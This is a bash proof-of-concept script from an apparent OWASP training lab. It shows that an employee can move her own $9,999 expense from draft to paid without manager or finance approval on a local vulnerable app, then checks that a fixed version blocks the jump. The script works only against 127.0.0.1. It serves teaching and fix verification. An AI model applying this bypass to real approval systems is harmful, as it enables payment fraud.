#!/usr/bin/env bash
# ARES OWASP Lab 004 — Broken Approval Workflow (Insecure Design) — PoC
# Observable side effect: employee Alice jumps her own $9999 expense straight
# from "draft" to "paid", skipping manager + finance approval. Fixed rejects it
# and only the correct role-ordered flow reaches "paid".
# Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4004}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null "$BASE/api/expenses/1" && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares004_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares004_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }
trans() { curl -s -X POST "$BASE/api/expenses/1/transition" -H "Authorization: Bearer $1" -H 'Content-Type: application/json' -d "{\"to\":\"$2\"}"; }

echo "== [VULNERABLE] src/app.js =="
start src
echo "-- Initial state:"; curl -s "$BASE/api/expenses/1"; echo
echo "-- Alice (employee, owner) requests transition draft -> paid directly:"
ATTACK=$(trans tok_alice paid); echo "   $ATTACK"
if echo "$ATTACK" | grep -q '"status":"paid"'; then
  echo ">>> WORKFLOW BYPASS CONFIRMED: expense PAID with zero approvals."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js =="
start fixed
echo "-- Alice tries the same illegal jump draft -> paid:"
DEF=$(trans tok_alice paid); echo "   $DEF"
echo "-- Correct ordered flow (each step by the right role):"
echo "   submit (alice):          $(trans tok_alice submitted)"
echo "   manager approve (carol): $(trans tok_carol manager_approved)"
echo "   finance approve (dave):  $(trans tok_dave finance_approved)"
echo "   finance pay (dave):      $(trans tok_dave paid)"
if echo "$DEF" | grep -q 'illegal transition'; then
  echo ">>> FIX VERIFIED: illegal jump blocked; only the role-ordered flow pays out."
else
  echo ">>> FIX FAILED"; exit 1
fi
